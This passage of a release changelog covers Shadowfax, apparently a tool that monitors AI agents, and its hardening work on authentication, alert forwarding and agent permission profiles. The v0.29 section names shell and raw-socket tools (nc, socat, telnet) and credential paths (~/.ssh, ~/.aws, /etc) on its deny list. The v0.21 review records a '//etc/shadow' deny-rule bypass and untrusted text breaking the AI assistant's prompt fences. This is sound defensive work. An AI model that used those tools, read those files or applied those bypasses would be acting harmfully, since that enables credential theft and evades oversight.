- 900 API checks, passing on SQLite and PostgreSQL. 26 are new. Among them:
  the compose file's security properties, the password script run twice, the
  start-up wait, and the rewritten-history case above.
- Live, without Docker (Docker Hub isn't reachable from where I build): the
  password file against a PostgreSQL login that requires it (right, wrong,
  empty and missing files), a backup and restore round trip with the guide's
  exact `pg_dump` and `psql` options, the real Caddyfile in front of Shadowfax,
  and the database stopping and starting under a running Shadowfax.
- CI now starts the compose file the way the guide does, replays the attack
  against it, restarts it and takes a backup. That needs the new ci.yml.

## Version 0.33.0

Production hardening. Until now the README listed two reasons Shadowfax wasn't
ready for a shared deployment: passwords were hashed with PBKDF2, and session
tokens never changed for 12 hours. Both are fixed.

### argon2id passwords

- New passwords are hashed with **argon2id** (`argon2-cffi`) using OWASP's
  recommended settings: 19 MiB of memory, two passes, one lane. argon2 is
  memory-hard, so guessing passwords on a GPU costs far more than with PBKDF2.
- **Nobody has to reset anything.** PBKDF2 hashes from older versions still
  work, and each one is replaced with argon2id the next time its owner signs
  in. The same happens automatically if the settings are raised in future.
- The fake check for a username that doesn't exist now does argon2 work too,
  so response times still don't reveal which accounts exist.
- Each hash holds 19 MiB while it runs, so at most four run at once. Without
  that limit, a burst of sign-in requests could use most of a gigabyte.

### Rotating session tokens

- A sign-in still lasts up to 12 hours, but each **token only lasts 30
  minutes**. `POST /auth/refresh` swaps it for a new one, and the old one keeps
  working for 30 seconds so requests already on their way don't fail.
- The **dashboard swaps its token in the background** every 10 minutes. Tabs
  share one token, so they take turns using a Web Lock and pick up a token
  another tab already swapped.
- The **CLI swaps its saved token** before a command once it's due.
- **Reuse detection.** If a token that was already swapped is used to refresh
  again, someone else has a copy of it. Shadowfax can't tell which side is
  the real user, so it ends the whole session and raises a new high alert,
  **`session_token_reuse`** (ATT&CK T1550). Detector categories: 28 to **29**.
  A second refresh within the 30 second grace period gets a `409` instead,
  so a double-click or a network retry isn't mistaken for an attack.
- Signing out ends every token in the session, including the one still in its
  grace period. The live stream follows the session through refreshes.
- New settings: `SHADOWFAX_SESSION_HOURS` (default 12) and
  `SHADOWFAX_SESSION_IDLE_MINUTES` (default 30).
- **Upgrading signs everyone out once.** Sessions from before v0.33 can't
  rotate, so they're ended when the new version starts.

### Tested

- 874 API checks, passing on SQLite and PostgreSQL. 41 of them are new. They
  include eight simultaneous refreshes of one token (exactly one wins), an old
  PBKDF2 account signing in and being upgraded, and the hashing limit under 16
  parallel requests.
- 62 browser checks. The new ones swap the token in a real browser and race two
  tabs against each other, then wait past the grace period to prove both moved
  to the new token without tripping reuse detection.
- Every new safeguard was removed once, deliberately, to make sure a test
  fails without it. One test was missing (opening the live stream with an
  already-replaced token) and has been added.

## Version 0.32.0

PostgreSQL support. SQLite is still the default and still needs nothing set up,
but it only lets one process write at a time. Set `SHADOWFAX_DATABASE_URL` to a
PostgreSQL database and Shadowfax runs there instead, with nothing else changed.

```bash
SHADOWFAX_DATABASE_URL=postgresql://shadowfax:secret@db-host:5432/shadowfax
```

### How it works

- **One set of queries.** I didn't want two copies of every query to keep in
  step, so `db.py` keeps its SQL and a new module, `pgcompat.py`, gives it a
  connection that behaves like the sqlite3 one. It translates the handful of
  SQLite-only pieces on the way through (`?` placeholders, `datetime('now')`,
  `INSERT OR IGNORE`, `json_extract`, `PRAGMA table_info`). Two queries were
  changed so they mean the same thing on both databases.
- **The write lock.** The ledger, sign-in failure counts, the last-admin guard
  and the two-factor step all depend on SQLite's `BEGIN IMMEDIATE` so that two
  requests can't act on the same read (v0.21). On PostgreSQL the same code takes
  a transaction-scoped advisory lock. Tested by removing it: 32 parallel
  ingests then fork the ledger and the suite fails.
- **Same answers on both.** Text columns use byte-order collation, so sorting
  and comparisons match SQLite even on a server set to `en_US`. Free-text search
  still ignores case (SQLite's `LIKE` does, PostgreSQL's doesn't, so it becomes
  `ILIKE`). A new check covers the search.
- `psycopg[binary]` is added to `requirements.txt`, so the Docker image can talk
  to PostgreSQL out of the box.

### Tested

- All 833 API checks pass on SQLite and on PostgreSQL 16 (with an `en-US`
  locale, the awkward case). CI runs the suite against a PostgreSQL service as
  well as SQLite.
- The scripted attack (`demo.py --assert`, 12 of 12) and the 57 browser checks
  pass against a live server on PostgreSQL.
- Found along the way: a two-factor test computed the same code twice, and on
  the slower run the 30-second step could roll over in between. It now reuses
  one code.

## Version 0.31.0

Sending alerts to a SIEM. A detection that only appears on Shadowfax's own
dashboard is one somebody has to remember to look at. Most teams already watch
one place — Splunk, Elastic, Sentinel, QRadar — and Shadowfax now arrives there.

### Where

- **Webhook:** each alert POSTed as JSON to `SHADOWFAX_FORWARD_WEBHOOK_URL`.
  With `SHADOWFAX_FORWARD_WEBHOOK_SECRET` set, signed: `X-Shadowfax-Signature:
  sha256=HMAC(secret, "<timestamp>.<body>")` beside `X-Shadowfax-Timestamp`, so
  a receiver can reject forged and replayed requests (the README shows the
  three-line check).
- **Syslog:** `SHADOWFAX_FORWARD_SYSLOG=udp://host:514` or `tcp://host:6514`,
  RFC 5424 (audit facility, severity mapped), TCP with RFC 6587 octet counting.
  The message is **CEF** by default — the format nearly every SIEM parses
  without configuration — or JSON. CEF escaping is strict: an alert message is
  partly attacker-chosen text (an agent's tool call, a scanner's banner), and
  `suser=admin` inside it must stay text, not become a field.
- `SHADOWFAX_FORWARD_MIN_SEVERITY` (default `medium`). Both destinations can be
  on at once.

### How it stays correct

- **Exactly once per destination.** A new `forward_outbox` table records every
  alert queued for every destination, keyed on (alert id, destination); alert
  ids are deterministic, so a rescan that rebuilds the same alert queues
  nothing. Restarts don't resend.
- **Never in ingest's way.** Alerts are queued in the same transaction that
  stores them, so a crash cannot lose one, and a background thread delivers
  them: exponential backoff from 5 seconds to an hour, eight attempts.
- **No history flood.** When a destination is first configured, every existing
  alert is recorded as a baseline and not sent (`SHADOWFAX_FORWARD_BACKFILL=1`
  sends them). **Reset to sample data** reloads the demo history with new event
  ids — and so new alert ids — and would have replayed all of it into the SIEM
  on every reset; found in the live test, and now a reset takes a fresh
  baseline. Ingest running alongside a reset is still forwarded.
- **A SIEM that stops receiving is a finding.** When an alert is given up on,
  `forward_failed` is written under a new platform actor, `shadowfax-forward`,
  and the detector raises **`forwarding_failed`** (high), naming the
  destination and the last error — at most once an hour per destination while
  it stays down. An attacker who can cut the path to the SIEM has blinded
  whoever watches it; the alerts are still in Shadowfax, but that should not be
  silent. Detector categories: twenty-seven → **twenty-eight**.
- **Not an SSRF:** destinations come only from the environment, never from the
  API; redirects are refused, not followed; five-second timeout.

### Seeing it

- `GET /forwarding` (admin): each destination, described without secrets or
  query strings, with sent / pending / failed / baseline counts, the last error
  and the last delivery. `shadowfax forwarding` prints it and exits non-zero
  while anything has failed — usable from monitoring.
- `POST /forwarding/test` / `shadowfax forwarding --test`: a test alert
  (severity `info`, category `forwarding_test`) to every destination now, with
  the result for each.

### Also

- Shadowfax's own actors (`shadowfax-auth`, `shadowfax-ingest`,
  `shadowfax-forward`) are now exempt from `dormant_reappearance` in code, not
  only through the policy's exempt list, which an older or edited policy may
  lack. All three are reserved: nobody can ingest as them.

### Verification

- **832** API checks (from 796), including real deliveries to a local HTTP
  receiver (signature verified), a UDP syslog listener and a TCP one (octet
  count checked), a 500, a redirect (refused, never followed) and an unreachable
  port. Ten mutations, each caught: the outbox replacing instead of ignoring
  (resends), history sent at switch-on, CEF `=` not escaped, redirects followed,
  give-ups not reported, the severity filter ignored, the signature not covering
  the timestamp, the dormancy exemption removed, never giving up, and reset
  replaying the sample data. The dormancy check passed its mutation at first —
  the events it used never reach the dormancy rule — and was rewritten to use
  ones that do.
- **Live:** a server started with both destinations, the scripted attack run
  against it: 23 alerts reached the webhook, all 23 with valid signatures, none
  twice; the same 23 arrived as CEF over syslog; none of the demo history was
  replayed by the demo's reset.
- **57** dashboard checks; replay: all 12 assertions held.

## Version 0.30.0

Screenshots. The README described a kill chain forming, a profile drafted from
behaviour, a host two scanners agree about — in words. Most people looking at a
repository will not run anything, so it now shows them.

- **Seven screenshots in the README:** the dashboard (worst first) at the top,
  and a gallery after Current Features: an incident with its completed kill
  chain, an agent beside its profile and its manifest, a drafted profile, a
  subject page, the Accounts drawer, and two-factor sign-in. Each has alt text.
- **`screenshots.py` makes all of them**, from a real instance after the
  scripted attack (`demo.py --fast`), so they are regenerated after a UI change
  rather than redrawn, and they never show a mock-up. It adds a little data of
  its own (two scanners on one host, a few accounts and keys, a user with
  two-factor on) so no screen is empty. The images live in `docs/screenshots/`.
- **CI checks them:** every image the README references must exist, be a real
  PNG, and have alt text, and no screenshot may sit unused. A folder that didn't
  get uploaded fails the build rather than showing a broken image.
- Taking them showed one rough edge: the Incidents drawer squeezed an actor's
  name beside its alert count until `demo-agent-1` wrapped one character per
  line. The name now has its own line, with the count beneath.
- `docs/` is excluded from the Docker build context.

### Verification

- **796** API checks (from 790), including the six for the screenshots;
  **57** dashboard checks (the incident checks pass on the new layout); replay:
  all 12 assertions held.
- Every screenshot was looked at after capture.

## Version 0.29.0

Drafting permission profiles. A profile (v0.16) is the strongest thing Shadowfax
knows about an agent — the one alert that needs no baseline — and the slowest to
write, because it means knowing every tool the agent needs.

### From what the agent did, not what it was given

The obvious shortcut is to copy the agent's capability manifest into its
profile. v0.18 decided against that, and this release keeps the decision: a
profile written from the configuration grants whatever the agent was given, and
"was it given more than it should have been?" is exactly the question
`excess_capability` asks. Copying the manifest would answer "no" by definition.

So **Draft a profile from what it did** (in an AI agent's drawer, analysts and
up) builds the draft from the agent's **tool calls**:

- **Granted:** the tools it called — except shells and raw sockets (`bash`,
  `sh`, `zsh`, `cmd`, `powershell`, `nc`, `ncat`, `socat`, `telnet`…).
- **Denied:** those risky tools, wherever the agent has them, called or merely
  configured. One it actually used is called out as a decision to make on
  purpose, not quietly granted.
- **Not granted:** configured tools it never called. Once the profile is saved
  they become `excess_capability` alerts — candidates to remove from the agent's
  configuration. The draft says so.
- **Targets:** the usual secrets denied (`~/.ssh/*`, `~/.aws/*`, `/etc/*`,
  `*.pem`); no allow-list guessed — targets vary too much, and a wrong guess
  either breaks the agent or grants too much. The draft says that too.
- **What it would have flagged:** the draft is run over the agent's own history,
  and every event it would report is counted by severity, so nobody saves a
  profile that would light up the agent's past without knowing.
- **Where to save it:** under the agent's own id, or its family pattern
  (`recon-agent-3` → `recon-agent-*`, governing every numbered instance). The
  narrower key is the default; if a profile already governs the agent, that key
  is preselected and marked "replaces the existing profile".

**Nothing is saved by drafting.** "Open in policy editor" puts the draft into the
policy text, and it takes effect only when an analyst presses Save — through
`PUT /policy` and the same validation as any hand-written profile.

Also: `GET /agents/{id}/profile-draft` and `shadowfax permissions <agent>
--draft`, which prints the JSON ready to paste, what it is based on and the
notes.

### Verification

- **790** API checks (from 772), including a round trip: a new agent is drafted,
  the draft is saved unedited and accepted by the policy validator, and it then
  raises exactly the alerts the draft said it would — two critical
  `permission_violation`s — plus `excess_capability` for the configured tool it
  never used. Six mutations, each caught: the manifest copied into the profile,
  risky tools granted, risky tools that were only configured ignored, the
  preview skipping targets, viewers allowed to draft, and the family pattern
  accepting ids with no separator. Two of them passed at first — the test data
  could not tell them apart — and the data was extended until it could.
- **57** dashboard checks (from 54): drafting from the drawer shows the evidence,
  the draft opens in the policy editor under the chosen key, and closing the
  editor without saving leaves the server's policy unchanged.
- Replay: all 12 assertions held.

## Version 0.28.0

Housekeeping: the dashboard's build toolchain.

`npm audit` had been reporting three issues since v0.25 (one moderate, two
high) — all in the **development** toolchain, none in what ships: Vite 5's
bundled esbuild let any website read responses from the local dev server, and
`source-map-js` had a denial-of-service bug. The fix the audit offered was a
major-version jump, which is why it waited for a release of its own.

- **Vite 5 → 8** (8.3.5) and **@vitejs/plugin-react 4 → 6** (6.1.2), both
  pinned exactly. Vite 8 builds with Rolldown instead of esbuild + Rollup.
  `npm audit`: **0 vulnerabilities**, runtime and development alike.
- The configuration needed no change — the dashboard uses nothing Vite 8
  removed. The comment in `vite.config.js` claiming the API sends "permissive
  CORS headers" had been wrong since v0.3.1 locked CORS down to the dashboard
  origin, and is corrected.
- **The image's build stage moves to Node 22.** Node 20 left long-term support
  in April 2026, and Vite 8 needs 20.19+ or 22.12+. Only that stage uses Node;
  nothing of it is in the image that runs.
- CI's `checks` job still builds on Node 20 (20.19+, which Vite 8 accepts).
  Moving it, and the actions GitHub is warning about, is a ci.yml change; it is
  on the roadmap to batch with the next one rather than ask for another paste.

Nothing changes in the dashboard itself: same bundle size to within a kilobyte,
same screens.

### Verification

- Clean `npm ci` and production build under **Node 20.20** and **Node 22.23**.
  The lockfile carries Rolldown's and Lightning CSS's native bindings for every
  platform, including `linux-x64-musl` (the Alpine build stage) and
  `win32-x64-msvc` (a Windows checkout). The Alpine image itself could not be
  built here (Docker Hub is unreachable from the build sandbox); the CI
  `container` job is the first build of it.
- The Vite 8 dev server starts and serves the app with React refresh.
- **772** API checks, **54** dashboard checks and the **5** `--required-2fa`
  checks all pass against the Vite 8 build; replay: all 12 assertions held.

## Version 0.27.0

Finishing two-factor: making it **required** for administrators, and replacing
recovery codes without turning it off and on.

### `SHADOWFAX_REQUIRE_ADMIN_2FA=1`

- An admin without two-factor signs in to the **enrolment screen and nothing
  else**: the whole screen, no close button, only "turn it on" or "sign out".
  Behind it the server refuses that session everything else — the API, ingest,
  the live stream — exactly as it does a must-change password, from the same
  single check (`_session_restriction`), so no endpoint can disagree with
  another. Once the first code is confirmed the same session carries on, with
  no second sign-in.
- While it is required, an admin **cannot turn their own two-factor off** (409).
  The lost-phone path is unchanged: another admin removes it (which raises
  `mfa_removed`), and the next sign-in leads straight back to enrolment.
- Demoting an admin to analyst lifts the requirement for them at once.
- Viewers, analysts and API keys are not affected.
- An environment setting, not detection policy: `PUT /policy` is open to
  analysts, and this guards the admins — the same reasoning as the sign-in
  throttle. Off by default.

### New recovery codes

**New recovery codes** in the Two-factor window (`POST /auth/totp/recovery-codes`):
the password and a current code from the app — a fresh set of codes is as good
as a second factor, so it costs as much as one. Every old code stops working,
the ten new ones are shown once, and the code used is spent like any sign-in
code. Wrong codes count towards lockout. Recorded as
`recovery_codes_regenerated`.

### Verification

- **772** API checks (from 751). Six mutations, each caught: the requirement
  ignored, enrolment endpoints closed to the held admin, the admin allowed to
  turn their own off, old recovery codes left working, the code that bought new
  ones left reusable, and the live stream ignoring the requirement. One check
  first caught its mutation by crashing rather than failing; it is now a named
  check.
- **54** dashboard checks (from 53): new recovery codes issued from the
  dashboard with a fresh code (the test waits out the 30-second step the
  sign-in code used, because a code works once).
- `test_dashboard.py --required-2fa`, a new mode for a server started with the
  switch on: the admin gets the enrolment screen and nothing else, cannot
  dismiss it, enrols, reaches a dashboard with data, and finds no "Turn off".
  5 checks, run here against such a server; removing the dashboard's gate fails
  it. Not part of CI, which would need a second server and a ci.yml change.
- Replay: all 12 assertions held.

## Version 0.26.0

Subject pages. Findings from other tools arrive about *subjects* — a file, a
host, a log workspace, or an actor Shadowfax already watches (v0.11). They were
shown the way an agent's tool calls are: as an event timeline. That is the right
view of what an actor *did*, and the wrong one for what has been *found about*
something, where the questions are who reported what, how bad, did anyone check
it, and does more than one tool agree.

### In the dashboard

- A **Subjects** button lists everything findings were reported about, worst
  first, then most recent: kind, name, worst severity, how many findings and how
  many are still open, which tools, and how many findings tools agreed on.
- A subject's drawer now leads with its **findings report**:
  - grouped **by the tool that reported them**, each with its versions, runs and
    when it last reported; tools and findings ordered worst first;
  - each finding's evidence, ATT&CK reference and recommendation, an
    `unvalidated` marker where the emitter did not check its own claim, and its
    analyst state — acknowledged, assigned — from the finding's alert;
  - **findings two tools agree on**, called out at the top: two scanners
    independently reporting the same thing is worth more than either alone, and
    the page should say so rather than leave the analyst to notice;
  - a finding the detector refused to raise is shown, marked "not raised", not
    hidden.
- The timeline is still there underneath.

### Elsewhere

- `GET /subjects` and `GET /subjects/{id}` (viewer and up). Subject ids may
  contain slashes (`log_workspace:tenant/ws-7`).
- `GET /actors/{id}` includes the report, so the drawer needs one request.
- `shadowfax subjects` lists them; `shadowfax subjects host:10.0.0.9` prints one
  report, grouped by tool, with `[unvalidated]`, `[acknowledged]` and agreed
  findings marked.
- `subjects.py` is a pure function of a subject's events and alerts — no
  database, no clock — so the same history always gives the same page.

No new files on the server side besides `subjects.py`, no new dependencies, no
new detector categories.

### Verification

- **751** API checks (from 733). Seven mutations, each caught by its own check:
  every key counted as corroborated, tools in name order instead of worst first,
  findings unsorted within a tool, acknowledged findings counted as open,
  unvalidated findings not counted, the subject list unsorted, and the
  corroborated finding's worst severity not tracked. Two ordering checks were
  vacuous at first — the test data already happened to be in the order being
  checked — and were fixed by reporting the findings and naming the tools so
  that the right order and the naive one differ.
- **53** dashboard checks (from 50): two tools report on a host; the Subjects
  drawer lists it with both tools; its drawer shows the findings grouped by
  tool, worst tool first, with the agreed finding called out.
- Replay: all 12 assertions held.

## Version 0.25.0

Two-factor sign-in. Throttling and lockout slow someone *guessing* a password;
they do nothing for someone who already *has* it — phished, reused, read over a
shoulder. A code from an authenticator app on the owner's phone does.

### Turning it on

The **Two-factor** button in the top bar, for any account:

1. The current password — a session left open on someone else's screen must
   not be enough to put the thief's phone on the account.
2. A QR code to scan into any authenticator app (Google Authenticator,
   Microsoft Authenticator, 1Password, Aegis…), with the key printed beneath it
   for typing in.
3. A first code from the app. **Nothing about sign-in changes until this code
   matches**, so a mistyped key cannot lock anyone out.

Then ten **recovery codes**, shown once, held on screen until dismissed, stored
only as fingerprints. Each works once in place of a code, for a lost phone.

### Signing in

The password, then a second screen for the code (or a recovery code). The CLI's
`shadowfax login` prompts for it the same way.

- **A code works once.** The step it was accepted for is stored, and that step
  and every earlier one are refused afterwards, so a code read over a shoulder
  or out of a proxy log cannot be replayed. The check runs under the database
  write lock, so two requests racing with the same code cannot both succeed.
- **One step of clock drift** either way (30 seconds), and no more.
- **Wrong codes are wrong passwords** as far as the throttle is concerned:
  backoff, lockout and `auth_failure` events alike. The password-only request
  that leads to the code screen is *not* counted — nothing has failed yet — but
  only that one attempt is withdrawn, never the earlier history, or anyone
  holding the password could reset the count between guesses at the code.
- A **wrong password** gives the same answer whether or not two-factor is on, so
  the endpoint does not reveal which accounts have it.

### Turning it off, and the lost phone

- Its owner turns it off with the password **and** a current code or recovery
  code. Wrong codes here are counted too; a right password does not wipe the
  count, so this cannot be used to guess codes either.
- An admin can **Remove 2FA** from someone else's account in the Accounts drawer
  (two presses). Their sessions end.
- Either way **`mfa_removed`** is raised — low when the owner did it, medium
  when an admin did (ATT&CK **T1556** Modify Authentication Process): it is the
  lost-phone case, and also the step an attacker holding an admin session takes
  before using a stolen password.
- `recover.py` keeps two-factor on by default — a forgotten password is not a
  lost phone, and removing it silently would make the console a way round it —
  and removes it with `--remove-2fa`, which the `console_recovery` alert names.

### Under the hood

- `totp.py`: RFC 6238 in the standard library — no new Python dependency —
  checked against the RFC's test vectors.
- The dashboard draws the QR code with the `qrcode` npm package (1.5.4, pinned;
  `npm audit` reports no issues in runtime dependencies). A screenshot of the
  QR was decoded during verification: it carries the same key printed under it.
  (`npm audit` does flag the dev-only Vite toolchain; that predates this
  release and is noted on the roadmap.)
- The TOTP secret is stored in the database, because checking a code needs it.
  Like everything else there, it is protected by whoever can read the file.
- Detector categories: twenty-six → **twenty-seven**.

Not yet: requiring two-factor for admins, and regenerating recovery codes
without turning it off and on. Both are on the roadmap.

### Verification

- **733** API checks (from 698), including the four RFC 6238 test vectors. Ten
  code mutations, each caught by its own check: replay allowed, the code-screen
  request counted as a failure, two-factor not enforced, a wrong code not
  counted, recovery codes reusable, the password check wiping the failure count
  on disable, disable without a code, an admin removal leaving sessions alive,
  recovery always removing two-factor, and no clock drift allowed.
- **50** dashboard checks (from 42): two-factor turned on from the dashboard
  with a code computed from the key on screen; recovery codes held on screen;
  sign-in asks for a code, refuses a wrong one, accepts the right one. Two UI
  mutations caught (the code not sent; recovery codes closable by a click
  outside). One check was found vacuous and replaced: "Escape keeps the codes
  on screen" passed with the code meant to guarantee it removed, because Escape
  never closes that window at all; the code was dead and is gone, and the check
  now clicks outside instead.
- Replay: all 12 assertions held.

## Version 0.24.0

Finishing the Accounts drawer. v0.23 could add users and reset passwords; it
could not change what an account is allowed to do, or switch one off — the
two things an admin actually needs on the day someone changes team or leaves.

### Roles

- Each user's row has a role selector. Choosing a new role shows **Confirm**;
  nothing changes on the server until it is pressed, and pressing anything else
  puts the selector back.
- The role applies **to live sessions at once** — the session lookup reads the
  role from the user record on every request — so a demotion does not wait for
  a sign-out.
- **Making someone an admin raises `admin_role_granted`** (medium, ATT&CK
  **T1098** Account Manipulation). v0.23 alerted on a *new* admin account;
  promoting an existing one is the same foothold without the new name that
  would make it stand out.

### Disabling

- **Disable** (two presses) ends every session the account has and refuses its
  sign-in. Nothing is deleted: everything the account did keeps a name attached.
  **Enable** brings it back.
- A disabled account signing in with the **right** password is told the account
  is disabled (403); with a wrong one it gets the same answer as any other
  failure, so the message tells nobody anything they did not already know. The
  attempt is throttled like any refusal and written into the ledger as
  `auth_disabled_account` — a disabled account being used is often the reason
  it was disabled.
- Defence in depth: the session lookup itself refuses any session belonging to a
  disabled account, so a session that somehow survived is still dead.
- `recover.py` re-enables the account it recovers — a recovery that left the
  account switched off would not recover it — and says so.

### Guards

- An admin cannot change **their own** role or disable **themselves**; another
  admin has to. A one-click way to lock yourself out is not a feature.
- The **last enabled admin** can be neither demoted nor disabled (409). Through
  the API the caller is always another enabled admin, so this guard exists for a
  race: two admins demoting each other at the same moment, both already past the
  role check. It runs under the database write lock, and the test replays exactly
  that race.

`PATCH /users/{name}` takes `role`, `disabled`, or both. Changes are recorded as
`user_role_changed`, `user_disabled` and `user_enabled`, naming who made them.
Detector categories: twenty-five → **twenty-six**.

### Verification

- **698** API checks (from 672). Eight code mutations, each caught by its own
  check: the session lookup ignoring `disabled`, disabling without ending
  sessions, sign-in ignoring `disabled`, the self-change guard removed, the
  last-admin guard removed, `admin_role_granted` firing for any promotion,
  recovery not re-enabling, and role changes not recorded.
- **42** dashboard checks (from 37): a role change needs its confirmation and
  only then reaches the server; disabling needs a second press, shows the
  account as disabled, and that account cannot sign in; Enable restores it.
  Both confirmations mutation-tested.
- Replay: all 12 assertions held.

## Version 0.23.0

The roadmap's oldest dashboard gap: accounts. The endpoints for users and API
keys have existed since v0.3.1 and have been admin-only throughout, but the only
way to use them was `curl`. An admin now has an **Accounts** drawer.

### The Accounts drawer

- **Users**: every account with its role, whether its password must be changed,
  and when it was last set. **Add user** takes a name and a role; Shadowfax
  generates the password. **Reset password** generates a new one and signs the
  user out everywhere (the v0.19 reset, now with a button). There is no reset
  button on your own row — changing your own password asks for the current one,
  from the top bar.
- **API keys**: prefix, label, created, last used. **New API key** takes a
  label; **Revoke** stops a key at once.
- **Every secret is shown exactly once** — Shadowfax keeps only fingerprints —
  in a box that has to be dismissed on purpose ("I have stored it"). While it is
  on screen the drawer will not close: not on Escape, not on a click outside,
  not on its own close button. Losing a password nobody has written down yet to
  a stray keypress would be worse than the inconvenience.
- **Reset and revoke take two presses**: the button turns into "Confirm reset"
  or "Confirm revoke". Not a browser `confirm()` dialog, which blocks the page.

### Server changes

- `POST /users` accepts `generate: true` instead of a password: the password is
  chosen by Shadowfax, returned once, and the account is **must-change**,
  because the admin has seen it — the same reasoning as a reset. Giving both or
  neither is refused. An admin-chosen password behaves as before.
- **Account changes are evidence.** Creating a user, issuing an API key and
  revoking one are written into the ledger under `shadowfax-auth` — who did it,
  the account or the key's prefix and label, never a password or a key — when
  self-monitoring is on, exactly like sign-ins.
- **New detector, `admin_account_created`** (medium, ATT&CK **T1136** Create
  Account): a new administrator is usually a colleague being onboarded, and is
  also the classic way to keep a foothold. Only Shadowfax's own actor counts.
  Detector categories: twenty-four → **twenty-five**.
- `console_recovery` (v0.22) is now mapped to ATT&CK **T1098** Account
  Manipulation. T1136 is added to the shared technique registry.
- "new admin" / "admin account" in a natural-language search finds the new
  category.

Not yet: changing a user's role, or disabling an account. There is no endpoint
for either, and the drawer does not pretend otherwise.

### Verification

- **672** API checks (from 649). Eight code mutations, each caught by the check
  written for it: generated accounts not marked must-change, the detector firing
  for any role, or for any actor, account creation or key revocation not
  recorded, a key leaking into its own ledger event, and the T1136 mapping
  removed.
- **37** dashboard checks (from 28): the drawer lists users and marks you; adding
  a user shows a password once, **and that exact password signs in** (checked
  through the API, as must-change); Escape is held while a secret is on screen;
  a key is issued, listed, needs a second press to revoke, and disappears; and
  Escape closes the drawer once nothing secret is showing. Both safeguards
  mutation-tested: removing the Escape hold, and removing the second press, each
  fails its check.
- Replay: all 12 assertions held.

## Version 0.22.0

Two things that were on the roadmap and that anyone running Shadowfax for real
would hit: what to do when the admin password is gone, and a dashboard that
ignored the Escape key.

### Locked out of your own Shadowfax (`recover.py`)

Until now, losing the only admin password — or missing the generated one before
it scrolled out of the container log — left one way back in: delete the volume
and start again, losing every event the ledger held. A tamper-evident evidence
store whose recovery procedure is "throw the evidence away" is not much of one.

```bash
docker exec -it shadowfax python recover.py admin
```

- **Runs where the database is, never over the network.** Anyone able to run it
  can already read and rewrite the database file, so it grants nothing new.
  There is no API endpoint for this and there will not be one.
- **Generated, shown once.** The new password is chosen by Shadowfax and printed
  to that terminal only — not to the server log, and never taken as an argument,
  where shell history would keep it. You type the username a second time to
  confirm (`--yes` skips this for scripts).
- **Must-change, sessions ended, lockout cleared.** The same treatment as an
  admin reset (v0.19): the next sign-in can do nothing but choose a new
  password, every session the account had is ended, and its sign-in failures
  are cleared so a lockout does not outlive the reset.
- **Recorded, and alerted on.** A `console_password_reset` event is written into
  the ledger under `shadowfax-auth` — the account, its role, the OS user who ran
  the command, how many sessions were ended; never the password — and a new
  detector raises **`console_recovery`** (high). It is recorded **even when
  self-monitoring is switched off**: a reset that bypassed every sign-in check
  is the owner on a bad day or someone with a shell on the server, and an
  analyst should not have to guess which from silence. Only the platform's own
  actor counts; v0.21 already refuses ingest under `shadowfax-auth`, so the
  event cannot be forged over the API.
- An unknown username is refused with the list of admins that do exist; a
  missing database is reported rather than quietly created.

Detector categories: twenty-three → **twenty-four**. `console_recovery` is a
native category, so an ingested finding cannot claim it, and "console" or
"recovery" in a natural-language search finds it.

### Escape closes drawers

The roadmap has carried this since v0.16, when a browser test turned out to
have been pressing Escape and leaving a drawer open over the table. Escape now
closes the topmost layer — the explanation, then the lockouts, digest or
incidents drawer, then the actor drawer — one per press. The policy editor and
the password form deliberately ignore it: both hold typed input, and a stray
keypress should not throw away an unsaved policy.

### Housekeeping

- ROADMAP: "Publish the image" was still unticked two releases after it shipped.

### Verification

- **649** API checks (from 629). Five code mutations, each caught: recovery not
  marking must-change, not ending sessions, not clearing failures, recording
  only when self-monitoring is on, and the detector honouring the event type
  under any actor.
- **28** dashboard checks (from 26), including that Escape closes a drawer and
  that it leaves the policy editor open. Both mutation-tested: with the handler
  removed, and with Escape made to close the policy editor, the matching check
  fails.
- Recovered a live server's admin while it was running: the old password and
  every old session refused, the new one signed in as must-change, changed
  through the dashboard flow, the alert raised, the ledger still verified.
- Replay: all 12 assertions held.

## Version 0.21.0

An independent security review. A separate reviewer read the whole codebase
with fresh eyes and no knowledge of the reasoning behind it, reproduced
everything it reported against a running server, and found **fifteen
confirmed defects** — three of them high. v0.18's forged-alert hole had sat
unnoticed from v0.11 to v0.18; this was the search for others like it, and
there were. Every finding below is fixed, and every reproduction is now a
regression check.

### High

1. **An ingest key could switch off the login throttle.** `timestamp` accepted
   any string. One event with a timezone offset posted to Shadowfax's own
   `shadowfax-auth` actor made every later self-monitoring write compare naive
   and offset-aware datetimes and fail — so every failed sign-in returned 500
   instead of counting toward a lockout: an unlimited password oracle, with no
   audit trail, and password change and reset broken too.
2. **One request took `/incidents` and `/digest` down for everyone.** Python
   3.11's `fromisoformat` accepts *any* character between date and time, and
   incident sorting turned each character into `chr(255 - ord(c))`, which
   raises above U+00FF. Events are append-only, so the fix was an admin wiping
   all data.
3. **Concurrent ingests forked the ledger.** The head was read before the write
   lock was taken, so parallel requests chained to the same parent. The ledger
   then reported tampering that never happened — and, since verification stops
   at the first break, hid any real tampering after it.

### Medium

4. **Finding de-duplication ignored the subject**, so a finding about a decoy
   could pre-empt the id a real scanner would later compute for a production
   host, which was then skipped as "already known".
5. **Backdated events silently erased alerts.** Posting an "approved" privilege
   change one second before a fired `privilege_escalation` retired the alert.
6. **Ingest clients could write to Shadowfax's own audit actors** — a forged
   `password_reset … reset_by: admin` was indistinguishable from a real one.
7. **The login throttle could be raced.** Forty concurrent wrong guesses all got
   a real password check against a policy of five.
8. **Unauthenticated disk growth.** A failed sign-in stored the attempted
   username, unbounded, in a ledger that is never pruned: 2 MB per request.
9. **Must-change sessions could still ingest and stream**, through paths that
   bypassed the v0.19 check.
10. **Ingest keys could read alerts** through ingest responses, though they get
    403 on `GET /alerts`.
11. **`docker compose` published admin/admin on every network interface.**

### Low

12. `//etc/shadow` slipped past a `/etc/*` denial (POSIX `normpath` keeps a
    leading double slash).
13. Untrusted text could close the investigation assistant's prompt fences.
14. `shadowfax` + a zero-width space passed the reserved-emitter check.
15. The CLI sent its saved token to any `--url`, and followed redirects across
    hosts with the token attached.

### Fixed

- **Timestamps** (1, 2): one strict ISO 8601 shape at the door, offsets
  converted, stored as naive UTC (`timeutil.normalise`); stored values read back
  defensively as naive UTC everywhere (`timeutil.parse`), so a database
  poisoned before v0.21 cannot break anything either. Incident sorting uses the
  parsed time.
- **The ledger** (3): the head is read under `BEGIN IMMEDIATE`. 32 concurrent
  ingests now leave a ledger that verifies, with the head counting every entry.
- **Subject-scoped re-ingest** (4): de-duplication and external alert ids include
  the subject. Ingested alerts get new ids on upgrade, so acknowledgements on
  them start fresh.
- **History is never rewritten silently** (5). Late events are evidence and still
